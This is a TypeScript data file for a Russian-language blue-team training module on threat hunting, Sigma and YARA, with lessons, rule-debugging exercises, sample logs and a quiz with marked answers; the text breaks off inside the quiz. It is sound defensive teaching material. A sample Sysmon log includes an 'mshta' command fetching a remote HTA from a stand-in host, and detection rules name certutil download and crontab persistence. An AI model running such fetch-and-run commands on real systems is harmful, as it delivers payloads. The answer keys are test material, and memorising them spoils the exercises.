import type { CurriculumModule } from '../types';

export const MODULE_B16_DATA: CurriculumModule = {
  moduleId: 'mod_b16',
  moduleNumber: 21,
  moduleCode: 'B16',
  shortTitle: 'Sigma & YARA',
  sectorId: 4,
  track: 'blue',
  title: 'Threat Hunting и правила детекта: Sigma и YARA',
  subtitle:
    'Проактивная охота за угрозами по гипотезам и MITRE ATT&CK, разработка кросс-SIEM правил детекта Sigma, сигнатурный анализ файлов с YARA и поиск аномалий в Sysmon и сетевых логах.',
  estimatedMinutes: 75,
  examXp: 550,
  completionMessage:
    'Модуль B16 освоен: вы умеете формулировать гипотезы Threat Hunting, писать и отлаживать правила Sigma и YARA и снижать уровень ложных срабатываний.',
  externalLab: {
    platform: 'CyberDefenders',
    title: 'Threat Hunting & Detection Labs (CyberDefenders)',
    url: 'https://cyberdefenders.org/blueteam-ctf-challenges/',
    objective:
      'Пройдите 1–2 бесплатных сценария Blue Team по анализу телеметрии и правилам детекта на CyberDefenders.',
    isFree: true
  },
  lessons: [
    {
      lessonId: 'les_b16_1',
      title: '1. Методология Threat Hunting, гипотезы и Pyramid of Pain',
      screens: [
        {
          screenId: 'b16_1_s1',
          title: 'От реактивных алертов к проактивной охоте',
          content:
            'Классический SOC реагирует на уже сработавшие правила SIEM. Threat Hunting (охота за угрозами) исходит из принципа Assume Breach: аналитик формулирует проверяемую гипотезу и ищет в телеметрии техники, которые обошли базовые алерты.',
          bullets: [
            '**Цикл охоты:** гипотеза (на основе MITRE ATT&CK или Threat Intel) -> проверка телеметрии -> выявление аномалии -> перевод находки в постоянное правило детекта.',
            '**Качество телеметрии:** без логов создания процессов (Sysmon Event ID 1 / auditd), PowerShell ScriptBlock (4104) и DNS-запросов охотник слеп.',
            '**Результат успешной охоты:** даже если компрометация не найдена, команда выявляет пробелы в логировании и усиливает покрытие детекта.'
          ]
        },
        {
          screenId: 'b16_1_s2',
          title: 'Пирамида боли (Pyramid of Pain) в детекте',
          content:
            'Пирамида боли Дэвида Бьянко ранжирует индикаторы по тому, насколько сложно злоумышленнику их сменить при обнаружении.',
          bullets: [
            '**Нижние уровни (просто сменить):** хэши файлов (Trivial), IP-адреса (Easy), доменные имена (Simple) — атакующий меняет их за минуты.',
            '**Верхние уровни (больно сменить):** артефакты сети/хоста, инструменты и особенно **TTP (тактики, техники и процедуры, Tough)**.',
            '**Правило Detection Engineering:** опирайте правила Sigma на поведение (TTP), а хэши и IP используйте лишь как быструю блокировку на периметре.'
          ],
          callout:
            'Детект на уровне TTP (например, аномальное дерево процессов или доступ к LSASS) переживает смену IP, домена и перекомпиляцию бинарника.'
        }
      ],
      mediaSpec: {
        durationSec: 45,
        visualDescription:
          'Пирамида боли от хэшей в основании до TTP на вершине и цикл перевода гипотезы Threat Hunting в правило SIEM.',
        voiceoverText:
          'Хэш файла атакующий сменит за секунду, а вот переписать технику закрепления или поведение процесса гораздо сложнее. Поэтому зрелый детект строится вокруг TTP.'
      },
      interactive: {
        type: 'vector_triage',
        title: 'Выбор стратегии Threat Hunting и уровня детекта',
        scenarios: [
          {
            scenarioId: 'b16_1_s1',
            title: 'Проектирование устойчивого детекта после анализа инцидента',
            roleBadge: 'BLUE TEAM // REMEDIATION',
            affinityTag: 'blue',
            context:
              'После расследования инцидента с запуском скрытого скрипта из офисного документа аналитик получил SHA-256 файла, IP сервера C2 и цепочку процессов `WINWORD.EXE -> powershell.exe` с флагом кодирования. Что положить в основу долгосрочного правила SIEM?',
            options: [
              {
                optionId: 'b16_1_s1_o1',
                label: 'Детект поведения (TTP): порождение интерпретатора (powershell/cmd/wscript) дочерним от офисного приложения с логированием командной строки',
                metricsBadge: 'Pyramid: Tough (TTP) | Устойчивость: Высокая',
                isOptimal: true,
                consequenceLog:
                  '[+] Правило ловит всю категорию фишинговых макросов независимо от смены хэша, домена и IP атакующего.',
                explanation:
                  'Поведенческий детект родительского и дочернего процесса работает на вершине Пирамиды боли (TTP) и не ломается при переупаковке файла.'
              },
              {
                optionId: 'b16_1_s1_o2',
                label: 'Ограничиться блокировкой одного SHA-256 хэша файла на EDR',
                metricsBadge: 'Pyramid: Trivial | Устойчивость: Минимальная',
                isOptimal: false,
                consequenceLog:
                  '[!] Через 10 минут пришла новая рассылка с добавленным пробелом в документе — SHA-256 изменился, алерт не сработал.',
                explanation:
                  'Хэш — самый хрупкий индикатор: изменение одного байта полностью обходит проверку.'
              },
              {
                optionId: 'b16_1_s1_o3',
                label: 'Блокировать только одиночный внешний IP без анализа логов процессов',
                metricsBadge: 'Pyramid: Easy | Устойчивость: Низкая',
                isOptimal: false,
                consequenceLog:
                  '[!] Атакующий сменил облачный прокси-IP, и повторное заражение прошло незамеченным.',
                explanation:
                  'Блокировка IP полезна для быстрого сдерживания, но не заменяет поведенческое правило детекта.'
              }
            ]
          },
          {
            scenarioId: 'b16_1_s2',
            title: 'Формулировка проверяемой гипотезы Threat Hunting',
            roleBadge: 'BLUE TEAM // REMEDIATION',
            affinityTag: 'blue',
            context:
              'Команда готовит еженедельную сессию Threat Hunting по инфраструктуре Windows/Linux. Какая формулировка гипотезы является корректной и измеримой?',
            options: [
              {
                optionId: 'b16_1_s2_o1',
                label: 'Проверить за 14 дней все события создания новых служб (Event ID 7045) и systemd-юнитов с бинарниками вне стандартных системных каталогов',
                metricsBadge: 'MITRE T1543 | Конкретный источник данных',
                isOptimal: true,
                consequenceLog:
                  '[+] Запрос выполнен по Event ID 7045 и auditd; выявлены 2 аномальных юнита и 1 пробел в логировании.',
                explanation:
                  'Сильная гипотеза привязана к конкретной технике MITRE ATT&CK, временному окну, источнику логов и критерию аномалии.'
              },
              {
                optionId: 'b16_1_s2_o2',
                label: 'Посмотреть все логи всех серверов за год, чтобы найти что-нибудь подозрительное',
                metricsBadge: 'Нет фокуса | Риск утонуть в шуме',
                isOptimal: false,
                consequenceLog:
                  '[!] Запрос в SIEM упал по таймауту; аналитики потратили смену без результата.',
                explanation:
                  'Без конкретной техники и критерия аномалии охота превращается в хаотичный просмотр гигабайтов шума.'
              },
              {
                optionId: 'b16_1_s2_o3',
                label: 'Отключить алерты низкого приоритета и считать, что угроз нет',
                metricsBadge: 'Слепая зона | Отказ от охоты',
                isOptimal: false,
                consequenceLog:
                  '[!] Сокращение видимости скрыло ранние этапы разведки злоумышленника.',
                explanation:
                  'Отключение видимости не снижает риск — вместо этого нужно настраивать точные фильтры и проверять гипотезы.'
              }
            ]
          }
        ]
      }
    },
    {
      lessonId: 'les_b16_2',
      title: '2. Правила Sigma: структура YAML и снижение шума',
      screens: [
        {
          screenId: 'b16_2_s1',
          title: 'Зачем нужен открытый формат Sigma',
          content:
            'Sigma — это открытый вендоронезависимый формат описания правил детекта в YAML. Одно правило Sigma транслируется в запросы для Splunk, Elastic (KQL/Lucene), Microsoft Sentinel и других SIEM.',
          bullets: [
            '**`logsource`:** задаёт источник телеметрии (`category: process_creation`, `product: windows` или `linux`).',
            '**`detection`:** содержит именованные блоки выборки (`selection_*`), исключения (`filter_*`) и итоговое булево выражение `condition`.',
            '**Модификаторы полей:** `|endswith`, `|contains`, `|contains|all`, `|re` позволяют точно сопоставлять пути и аргументы командной строки.'
          ]
        },
        {
          screenId: 'b16_2_s2',
          title: 'Типичные ошибки в правилах Sigma',
          content:
            'Неаккуратное правило либо создаёт лавину ложных срабатываний (Alert Fatigue), либо молча не ловит реальную атаку из-за логической ошибки в `condition`.',
          bullets: [
            '**Список внутри одного поля:** в Sigma список значений под одним ключом (`CommandLine: ["-enc", "-e"]`) работает как **OR**, а для требования всех подстрок нужен модификатор `|contains|all`.',
            '**Забытое исключение:** если создан блок `filter_legit`, но он не добавлен в `condition: selection and not filter_legit`, фильтр не работает.',
            '**Слишком широкое условие:** поиск по одному слову вроде `curl` без контекста родительского процесса или пути завалит SOC шумом от системных обновлений.'
          ]
        }
      ],
      mediaSpec: {
        durationSec: 45,
        visualDescription:
          'Разбор YAML-правила Sigma: блоки logsource, selection, filter_main и итоговая строка condition с подсветкой булевой логики.',
        voiceoverText:
          'В правиле Sigma каждая мелочь в блоке detection важна. Забытый оператор not filter или слишком широкий contains превращают точный детект в тысячи ложных алертов.'
      },
      interactive: {
        type: 'http_inspect',
        title: 'Отладка и тюнинг правил Sigma',
        cases: [
          {
            caseId: 'b16_2_c1',
            title: 'Неподключённый фильтр исключений в правиле Sigma',
            briefing:
              'Правило Sigma на запуск `certutil` с сетевой загрузкой срабатывает на легитимного пользователя системы обновлений `SYSTEM\\UpdaterSvc`, хотя аналитик добавил блок `filter_updater`. Найдите строку ошибки и исправьте правило.',
            affinityTag: 'blue',
            mode: 'code_snippet',
            artifactName: 'rules/windows/proc_certutil_download.yml',
            standardRef: 'Sigma Spec · MITRE T1105',
            lines: [
              'title: Suspicious Certutil Network Download',
              'logsource:',
              '  category: process_creation',
              '  product: windows',
              'detection:',
              '  selection:',
              '    Image|endswith: "\\certutil.exe"',
              '    CommandLine|contains: ["urlcache", "verifyctl"]',
              '  filter_updater:',
              '    ParentImage|endswith: "\\CorpUpdaterSvc.exe"',
              '  condition: selection'
            ],
            vulnerableLineIndex: 10,
            vulnerabilityHint:
              'В строке 11 выражение `condition: selection` игнорирует объявленный блок `filter_updater`, поэтому легитимный процесс обновлений продолжает генерировать ложные алерты.',
            patches: [
              {
                patchId: 'b16_2_c1_p1',
                label: 'Исключить блок filter_updater в condition: selection and not filter_updater',
                codeDiff: '  condition: selection and not filter_updater',
                isSecure: true,
                responsePreview:
                  '[SIGMA CHECK] Legitimate CorpUpdaterSvc excluded; malicious certutil urlcache still triggers alert.',
                explanation:
                  'В Sigma все блоки фильтрации должны быть явно указаны в `condition` через `and not ...`, иначе движок их не применяет.'
              },
              {
                patchId: 'b16_2_c1_p2',
                label: 'Заменить condition на selection or filter_updater',
                codeDiff: '  condition: selection or filter_updater',
                isSecure: false,
                responsePreview:
                  '[ALERT] False positives increased 10x: every launch of CorpUpdaterSvc now triggers alert.',
                explanation:
                  'Оператор `or` добавляет совпадения фильтра к алертам вместо того, чтобы исключать их.'
              },
              {
                patchId: 'b16_2_c1_p3',
                label: 'Удалить поле CommandLine|contains из блока selection',
                codeDiff: '    Image|endswith: "\\certutil.exe"',
                isSecure: false,
                responsePreview:
                  '[ALERT] Rule now fires on every benign certutil certificate inspection.',
                explanation:
                  'Удаление уточняющего признака `CommandLine` резко расширяет правило и увеличивает шум.'
              }
            ]
          },
          {
            caseId: 'b16_2_c2',
            title: 'Слишком широкое правило на модификацию crontab в Linux',
            briefing:
              'Правило на обнаружение подозрительного закрепления в Linux срабатывает на каждое чтение `crontab -l` мониторингом. Найдите строку, вызывающую шум, и уточните детект.',
            affinityTag: 'blue',
            mode: 'code_snippet',
            artifactName: 'rules/linux/proc_cron_persist.yml',
            standardRef: 'Sigma Spec · MITRE T1053.003',
            lines: [
              'title: Suspicious Crontab Modification',
              'logsource:',
              '  category: process_creation',
              '  product: linux',
              'detection:',
              '  selection:',
              '    Image|endswith: "/crontab"',
              '    CommandLine|contains: "-"',
              '  condition: selection'
            ],
            vulnerableLineIndex: 7,
            vulnerabilityHint:
              'В строке 8 `CommandLine|contains: "-"` срабатывает на любой флаг, включая безопасный просмотр `crontab -l`. Нужно детектировать редактирование/замену или исключать `-l`.',
            patches: [
              {
                patchId: 'b16_2_c2_p1',
                label: 'Ограничить детект флагами редактирования (-e / -r) или добавить filter_list на -l',
                codeDiff:
                  '  selection:\n    Image|endswith: "/crontab"\n  filter_list:\n    CommandLine|contains: " -l"\n  condition: selection and not filter_list',
                isSecure: true,
                responsePreview:
                  '[SIGMA CHECK] Monitoring "crontab -l" muted; interactive edits and pipe imports detected.',
                explanation:
                  'Отделение чтения (`-l`) от записи/редактирования резко снижает шум, сохраняя видимость попыток закрепления.'
              },
              {
                patchId: 'b16_2_c2_p2',
                label: 'Поменять product: linux на product: windows',
                codeDiff: '  product: windows',
                isSecure: false,
                responsePreview:
                  '[ALERT] Rule no longer matches Linux telemetry at all (100% blind spot).',
                explanation:
                  'Неверный `logsource` отключает правило для целевой платформы.'
              },
              {
                patchId: 'b16_2_c2_p3',
                label: 'Понизить level до informational без изменения логики detection',
                codeDiff: 'level: informational',
                isSecure: false,
                responsePreview:
                  '[ALERT] SIEM storage and alert queue still flooded by harmless crontab -l events.',
                explanation:
                  'Снижение критичности не устраняет источник шума в самой логике отбора событий.'
              }
            ]
          }
        ]
      }
    },
    {
      lessonId: 'les_b16_3',
      title: '3. Сигнатуры YARA: строки, условия и контроль ложных срабатываний',
      screens: [
        {
          screenId: 'b16_3_s1',
          title: 'Анатомия правила YARA',
          content:
            'YARA — инструмент для классификации и поиска вредоносных файлов, скриптов и дампов памяти по комбинации текстовых, шестнадцатеричных и регулярных шаблонов.',
          bullets: [
            '**Секция `meta`:** автор, дата, описание, ссылка на семейство или технику MITRE ATT&CK (не влияет на сопоставление).',
            '**Секция `strings`:** текстовые строки (`ascii`, `wide`, `nocase`), байтовые последовательности `{ 4D 5A ?? ?? }` и регулярные выражения.',
            '**Секция `condition`:** логика срабатывания, например `uint16(0) == 0x5A4D and filesize < 2MB and 3 of ($s*)`.'
          ]
        },
        {
          screenId: 'b16_3_s2',
          title: 'Как писать быстрые и точные правила YARA',
          content:
            'Плохо написанное правило YARA тормозит сканирование файловой системы и даёт ложные срабатывания на легитимных системных утилитах.',
          bullets: [
            '**Ограничение по типу и размеру:** проверка заголовка (`uint16(0) == 0x5A4D` для PE или `uint32(0) == 0x464C457F` для ELF) и `filesize < 5MB` мгновенно отсекает нецелевые файлы.',
            '**Избегайте общих строк:** строки вроде `"http://"`, `"cmd.exe"` или `"CreateFile"` встречаются в тысячах легитимных программ.',
            '**Комбинируйте признаки:** используйте `all of ($api*) and 2 of ($cfg*)` вместо `any of them`.'
          ]
        }
      ],
      mediaSpec: {
        durationSec: 45,
        visualDescription:
          'Сравнение шумного правила YARA (any of them на общих строках) и точного правила с проверкой magic header, filesize и комбинации уникальных строк.',
        voiceoverText:
          'Хорошее правило YARA сначала отсекает чужие форматы по magic bytes и размеру файла, а затем требует совпадения сразу нескольких уникальных признаков.'
      },
      interactive: {
        type: 'http_inspect',
        title: 'Ревью и исправление правил YARA',
        cases: [
          {
            caseId: 'b16_3_c1',
            title: 'Шумное правило YARA с условием any of them',
            briefing:
              'При сканировании каталога `/usr/bin` и офисных файлов правило YARA сработало на 400 легитимных файлов. Найдите проблемную строку и выберите корректный патч.',
            affinityTag: 'blue',
            mode: 'code_snippet',
            artifactName: 'yara/suspicious_loader.yar',
            standardRef: 'YARA Best Practices · Performance & Accuracy',
            lines: [
              'rule Suspicious_PE_Loader {',
              '  meta:',
              '    author = "soc-team"',
              '  strings:',
              '    $s1 = "http://" ascii',
              '    $s2 = "VirtualAlloc" ascii',
              '    $s3 = "C0RP_M4RK3R_v9" ascii',
              '    $s4 = "config_beacon_99" ascii',
              '  condition:',
              '    any of them',
              '}'
            ],
            vulnerableLineIndex: 9,
            vulnerabilityHint:
              'В строке 10 условие `any of them` сработает на любом файле, где есть обычная строка `"http://"` или стандартный WinAPI `"VirtualAlloc"` — это гарантирует сотни ложных срабатываний.',
            patches: [
              {
                patchId: 'b16_3_c1_p1',
                label: 'Ограничить PE-заголовком (0x5A4D), размером файла и требовать уникальные маркеры',
                codeDiff:
                  '  condition:\n    uint16(0) == 0x5A4D and filesize < 5MB and ($s3 and $s4) and $s2',
                isSecure: true,
                responsePreview:
                  '[YARA SCAN] 0 false positives on benign corpus; target PE loader matched with 100% precision.',
                explanation:
                  'Проверка PE-сигнатуры (`MZ` / `0x5A4D`), лимит размера и обязательное совпадение уникальных маркеров делают правило быстрым и точным.'
              },
              {
                patchId: 'b16_3_c1_p2',
                label: 'Добавить модификатор nocase к строке $s1 = "http://"',
                codeDiff: '    $s1 = "http://" ascii nocase',
                isSecure: false,
                responsePreview:
                  '[ALERT] Adding nocase to a generic string with "any of them" creates even more false positives.',
                explanation:
                  'Модификатор `nocase` расширяет совпадение общей строки и только усиливает шум.'
              },
              {
                patchId: 'b16_3_c1_p3',
                label: 'Удалить секцию meta для ускорения сканирования',
                codeDiff: '// Removed meta section',
                isSecure: false,
                responsePreview:
                  '[ALERT] Meta is documentation only; false positives remain unchanged.',
                explanation:
                  'Секция `meta` не участвует в проверке файлов и не влияет на точность правила.'
              }
            ]
          },
          {
            caseId: 'b16_3_c2',
            title: 'Некорректная проверка ELF-заголовка в YARA',
            briefing:
              'Правило должно искать только Linux ELF-бинарники с подозрительными строками, но ошибочно сканирует текстовые логи и PDF. Найдите строку с ошибкой и исправьте условие.',
            affinityTag: 'blue',
            mode: 'code_snippet',
            artifactName: 'yara/linux_implant.yar',
            standardRef: 'YARA Spec · Magic Bytes',
            lines: [
              'rule Linux_Implant_Artifact {',
              '  strings:',
              '    $u1 = "/tmp/.cache_sync_sock" ascii',
              '    $u2 = "heartbeat_jitter_ms" ascii',
              '  condition:',
              '    filesize > 0 and all of ($u*)',
              '}'
            ],
            vulnerableLineIndex: 5,
            vulnerabilityHint:
              'В строке 6 условие `filesize > 0` пропускает любые текстовые файлы и логи (включая сами отчёты аналитиков SOC, где упомянуты эти строки!). Нужно проверить ELF magic bytes `0x464C457F`.',
            patches: [
              {
                patchId: 'b16_3_c2_p1',
                label: 'Добавить проверку ELF magic bytes (uint32(0) == 0x464C457F) и верхний лимит размера',
                codeDiff:
                  '  condition:\n    uint32(0) == 0x464C457F and filesize < 10MB and all of ($u*)',
                isSecure: true,
                responsePreview:
                  '[YARA SCAN] Text logs and incident reports skipped; ELF binaries scanned cleanly.',
                explanation:
                  'Проверка `uint32(0) == 0x464C457F` (little-endian `\\x7FELF`) гарантирует, что правило срабатывает только на реальных ELF-файлах.'
              },
              {
                patchId: 'b16_3_c2_p2',
                label: 'Заменить all of ($u*) на 1 of ($u*)',
                codeDiff: '    filesize > 0 and 1 of ($u*)',
                isSecure: false,
                responsePreview:
                  '[ALERT] Loosening string condition triggers even more false alerts on text files.',
                explanation:
                  'Ослабление условия без проверки формата файла увеличивает число ложных срабатываний.'
              },
              {
                patchId: 'b16_3_c2_p3',
                label: 'Проверить uint16(0) == 0x5A4D (заголовок Windows PE)',
                codeDiff: '    uint16(0) == 0x5A4D and all of ($u*)',
                isSecure: false,
                responsePreview:
                  '[ALERT] 0x5A4D is Windows PE (MZ), so Linux ELF implants will never match.',
                explanation:
                  '`0x5A4D` (`MZ`) — заголовок Windows PE; для Linux ELF используется `0x464C457F`.'
              }
            ]
          }
        ]
      }
    },
    {
      lessonId: 'les_b16_4',
      title: '4. Практика охоты: поиск аномалий в Sysmon и прокси-логах',
      screens: [
        {
          screenId: 'b16_4_s1',
          title: 'Охота по дереву процессов и LOLBins',
          content:
            'Атакующие всё чаще используют встроенные утилиты ОС (Living off the Land), поэтому охотник ищет не столько «плохое имя файла», сколько нетипичную связку `ParentImage -> Image` и подозрительные аргументы.',
          bullets: [
            '**Аномальные родители:** веб-сервер (`w3wp.exe`, `nginx`, `node`) или офисный пакет (`WINWORD.EXE`), порождающий системную оболочку или утилиту загрузки.',
            '**Подозрительные пути запуска:** исполняемые файлы, стартующие из `C:\\Users\\Public\\`, `%TEMP%`, `/tmp` или `/dev/shm`.',
            '**Анализ частоты (Stacking):** сгруппируйте события по `ParentImage + Image` и проверьте самые редкие (long-tail) комбинации в парке хостов.'
          ]
        },
        {
          screenId: 'b16_4_s2',
          title: 'Охота на C2-маяки (Beaconing) в сетевых логах',
          content:
            'Скрытый канал управления (C2) часто маскируется под обычный HTTPS-трафик, но выдаёт себя регулярностью интервалов и однотипным размером пакетов.',
          bullets: [
            '**Периодичность:** повторяющиеся подключения к одному внешнему домену каждые 60±5 секунд (jitter) в течение часов, в том числе ночью.',
            '**Аномальный User-Agent или SNI:** пустой, устаревший или несоответствующий браузеру `User-Agent`, недавно зарегистрированный домен.',
            '**Малый ровный объём:** сотни одинаковых ответов по 120–300 байт (команды «sleep / no-op») к редкому внешнему хосту.'
          ]
        }
      ],
      mediaSpec: {
        durationSec: 40,
        visualDescription:
          'Сравнение обычного веб-трафика (случайные интервалы и размеры) и C2-маяка (регулярные интервалы ~60с и ровный размер ответа).',
        voiceoverText:
          'Когда атакующий прячется в HTTPS, ищите ритм. Регулярные подключения к редкому домену с почти одинаковым интервалом и размером ответа выдают C2-маяк.'
      },
      interactive: {
        type: 'log_inspector',
        title: 'Охота за аномалиями в Sysmon и прокси-логах',
        cases: [
          {
            caseId: 'b16_4_c1',
            title: 'Аномальная связка процессов в Sysmon Event ID 1',
            briefing:
              'В ходе сессии Threat Hunting по рабочим станциям бухгалтерии выгружена сводка Sysmon Event ID 1. Найдите строку с подозрительным деревом процессов.',
            affinityTag: 'blue',
            artifactName: 'sysmon_eid1_hunt.log',
            lines: [
              '09:01:12 Parent=explorer.exe -> Image=C:\\Program Files\\Microsoft Office\\EXCEL.EXE User=CORP\\a.petrova',
              '09:04:30 Parent=services.exe -> Image=C:\\Windows\\System32\\svchost.exe User=NT AUTHORITY\\SYSTEM',
              '09:11:05 Parent=chrome.exe -> Image=C:\\Program Files\\Google\\Chrome\\chrome.exe --type=renderer User=CORP\\a.petrova',
              '09:14:42 Parent=EXCEL.EXE -> Image=C:\\Windows\\System32\\mshta.exe Cmd="mshta https://cdn-update-check.example/doc.hta" User=CORP\\a.petrova',
              '09:18:00 Parent=svchost.exe -> Image=C:\\Windows\\System32\\backgroundTaskHost.exe User=CORP\\a.petrova'
            ],
            targetLineIndex: 3,
            explanation:
              'В строке 4 процесс `EXCEL.EXE` породил LOLBin `mshta.exe` с удалённым URL `.hta` — классическая техника доставки полезной нагрузки (MITRE T1218.005).'
          },
          {
            caseId: 'b16_4_c2',
            title: 'Выявление C2-маяка (Beaconing) в агрегации прокси-логов',
            briefing:
              'Аналитик сгруппировал исходящие HTTPS-соединения за ночную смену (01:00–05:00) по домену, числу запросов и среднему интервалу. Найдите строку, указывающую на C2-маяк.',
            affinityTag: 'blue',
            artifactName: 'proxy_beaconing_stats.log',
            lines: [
              'dst=update.microsoft.com       reqs=4   avg_interval=3420s bytes_std=482100 host_count=120',
              'dst=api.github.com             reqs=18  avg_interval=412s  bytes_std=19420  host_count=14',
              'dst=telemetry-sync-88.example  reqs=240 avg_interval=60.2s bytes_std=12     host_count=1',
              'dst=fonts.gstatic.com          reqs=31  avg_interval=95s   bytes_std=84300  host_count=45',
              'dst=ntp.ubuntu.com             reqs=8   avg_interval=1800s bytes_std=48     host_count=22'
            ],
            targetLineIndex: 2,
            explanation:
              'В строке 3 один уникальный хост (`host_count=1`) сделал 240 ночных запросов к неизвестному домену с почти идеальным интервалом 60.2 с и минимальным разбросом размера ответа (`bytes_std=12`) — явный признак C2 beaconing.'
          }
        ]
      }
    }
  ],
  quiz: [
    {
      id: 'q21_1',
      question: 'На каком базовом допущении строится методология Threat Hunting?',
      options: [
        'Assume Breach — предполагается, что злоумышленник уже мог обойти периметр и базовые алерты',
        'Zero Logging — чем меньше логов, тем быстрее расследование',
        'Полное доверие всем внутренним хостам в LAN',
        'Ожидание звонка от внешних партнёров о взломе'
      ],
      correctIndex: 0,
      explanation:
        'Threat Hunting — проактивный поиск скрытых угроз по гипотезам в предположении, что часть атак могла не вызвать готовых алертов.',
      topicTags: ['threat-hunting', 'methodology']
    },
    {
      id: 'q21_2',
      question: 'Какой уровень Пирамиды боли (Pyramid of Pain) наиболее сложно изменить атакующему и поэтому наиболее ценен для правил детекта?',
      options: ['Хэши файлов (Hash Values)', 'IP-адреса', 'Доменные имена', 'TTP (тактики, техники и процедуры)'],
      correctIndex: 3,
      explanation:
        'TTP находятся на вершине пирамиды (Tough): смена поведения и цепочки техник требует от атакующего серьёзной переработки инструментария и процессов.',
      topicTags: ['pyramid-of-pain', 'detection']
    },
    {
      id: 'q21_3',
      question: 'В чём главное преимущество формата правил Sigma?',
      options: [
        'Единый открытый YAML-формат, который конвертируется в запросы для разных SIEM (Splunk, Elastic, Sentinel)',
        'Sigma заменяет антивирус и файрвол на хостах',
        'Sigma автоматически расшифровывает TLS-трафик',
        'Sigma работает только с логами DNS'
      ],
      correctIndex: 0,
      explanation:
        'Sigma стандартизирует описание правил детекта независимо от конкретного вендора SIEM.',
      topicTags: ['sigma', 'siem']
    },
    {
      id: 'q21_4',
      question: 'Что произойдёт в правиле Sigma, если объявить блок `filter_legit`, но оставить `condition: selection`?',
      options: [
        'Фильтр применится автоматически',
        'Блок `filter_legit` не будет учитываться, и ложные срабатывания продолжатся',
        'SIEM заблокирует всех пользователей',
        'Правило начнёт искать файлы YARA'
      ],
      correctIndex: 1,
      explanation:
        'В Sigma фильтры работают только тогда, когда явно включены в `condition` (например, `selection and not filter_legit`).',
      topicTags: ['sigma', 'tuning']
    },
    {
      id: 'q21_5',
      question: 'Какой модификатор в Sigma требует, чтобы в поле `CommandLine` присутствовали ВСЕ перечисленные подстроки одновременно?',
      options: ['|contains', '|contains|all', '|endswith', '|base64'],
      correctIndex: 1,
      explanation:
        'Обычный список под `|contains` объединяется по логическому ИЛИ (OR); модификатор `|all` меняет логику на И (AND).',
      topicTags: ['sigma', 'syntax']
    },
    {
      id: 'q21_6',
      question: 'Для чего в основном применяется инструмент YARA в работе Blue Team?',
      options: [
        'Для сопоставления и классификации файлов, скриптов и дампов памяти по текстовым и байтовым сигнатурам',
        'Для настройки маршрутизации BGP',
        'Для управления политиками паролей Active Directory',
        'Для генерации TLS-сертификатов'
      ],
      correctIndex: 0,
      explanation:
        'YARA позволяет точно находить образцы ВПО и специфические артефакты по набору строк, hex-паттернов и условий.',
      topicTags: ['yara', 'malware-analysis']
    },
    {
      id: 'q21_7',
      question: 'Зачем в секции `condition` правила YARA добавляют проверку `uint16(0) == 0x5A4D` и `filesize < 5MB`?',
      options: [
        'Чтобы ускорить сканирование и отсечь нецелевые файлы, проверяя только Windows PE-файлы разумного размера',
        'Чтобы зашифровать найденный файл',
        'Чтобы искать только файлы Linux ELF',
        'Чтобы отключить проверку секции strings'
      ],
      correctIndex: 0,
      explanation:
        'Проверка magic bytes и ограничения размера экономит ресурсы CPU и предотвращает ложные срабатывания на логах и архивах.',
      topicTags: ['yara', 'performance']
    },
    {
      id: 'q21_8',
      question: 'Какая проверка в YARA соответствует заголовку исполняемого файла Linux ELF?',
      options: [
        'uint16(0) == 0x5A4D',
        'uint32(0) == 0x464C457F',
        'uint16(0) == 0xD8FF',
        'filesize == 0'
      ],
      correctIndex: 1,
      explanation:
        'Файлы ELF начинаются с байтов `7F 45 4C 46`, что в little-endian `uint32(0)` записывается как `0x464C457F`.',
      topicTags: ['yara', 'elf', 'linux']
    },
    {
      id: 'q21_9',
      question: 'Почему условие `any of them` в правиле YARA с общими строками вроде `"http://"` считается антипаттерном?',
      options: [
        'Оно вызывает массовые ложные срабатывания на легитимных программах и текстовых файлах',
        'YARA не поддерживает ключевое слово `any`',
        'Оно работает только на macOS',
        'Оно удаляет проверенные файлы'
      ],
      correctIndex: 0,
      explanation:
        'Общие строки встречаются повсеместно; условие должно требовать комбинации специфичных маркеров и формата файла.',
      topicTags: ['yara', 'false-positives']
    },
    {
      id: 'q21_10',
      question: 'Какое событие Sysmon фиксирует создание нового процесса вместе с родительским процессом (`ParentImage`) и полной командной строкой?',
      options: ['Sysmon Event ID 1', 'Sysmon Event ID 22', 'Security Event ID 4625', 'Security Event ID 1102'],
      correctIndex: 0,
      explanation:
        'Sysmon Event ID 1 (Process Creation) — ключевой источник для охоты по дереву процессов и аргументам LOLBins.',
      topicTags: ['sysmon', 'threat-hunting']
    },
    {
      id: 'q21_11',
      question: 'Какой приём Threat Hunting (Stacking) помогает быстро находить редкие аномалии в большом парке хостов?',
      options: [
        'Группировка событий по признаку (например, ParentImage + Image) и анализ наименее частотных комбинаций (long tail)',
        'Случайный выбор одного сервера в месяц',
        'Удаление всех событий старше 1 часа',
        'Сортировка логов по алфавиту имени пользователя'
      ],
      correctIndex: 0,
      explanation:
        'Легитимное ПО запускается массово и однотипно, а вредоносные цепочки часто оказываются в самом хвосте распределения частот.',
      topicTags: ['threat-hunting', 'stacking']
    },
    {
      id: 'q21_12',
      question: 'Какой паттерн в прокси-логах сильнее всего указывает на работу C2-маяка (Beaconing)?',
      options: [
        'Сотни запросов от одного хоста к редкому домену через почти равные интервалы (~60 с) с минимальным разбросом размера ответа',
        'Однократная загрузка обновления ОС размером 500 МБ',
        'Обращения 100 сотрудников к корпоративной почте в 09:00',
        'Единичная ошибка 404 на favicon.ico'
      ],
      correctIndex: 0,
      explanation:
        'Регулярный ритм подключений и ровный малый размер ответов к редкому внешнему хосту — классический признак C2-маяка.',
      topicTags: ['beaconing', 'network-hunting', 'c2']
    },
    {
      id: 'q21_13',
      question: 'Почему связка `EXCEL.EXE -> mshta.exe` с URL в аргументах является высокоприоритетной находкой Threat Hunting?',
      options: [
        'Легитимная работа с таблицами Excel не должна порождать утилиту mshta.exe для загрузки удалённого HTA-скрипта (MITRE T1218.005)',
        'Excel не поддерживает работу по сети',
        'mshta.exe используется только в Linux',
        'Это стандартный способ сохранения файла в PDF'
      ],
      correctIndex: 0,
      explanation:
        'Запуск LOLBin `mshta.exe` из офисного приложения — характерный признак фишингового макроса или вредоносного вложения.',
      topicTags: ['lolbins', 'sysmon', 'mitre-attack']
    },
    {
      id: 'q21_14',
      question: 'Какой правильный финальный шаг после того, как гипотеза Threat Hunting подтвердила новую технику атаки?',
      options: [
        'Закрепить логику обнаружения в постоянном правиле детекта (Sigma/SIEM) и задокументировать плейбук реагирования',
        'Никому не рассказывать, чтобы сохранить секретность',
        'Удалить логи, чтобы освободить место на диске',
        'Ограничиться перезагрузкой SIEM'
      ],
      correctIndex: 0,
      explanation:
        'Главная ценность Threat Hunting — превращение разовой ручной находки в автоматический постоянный детект.',
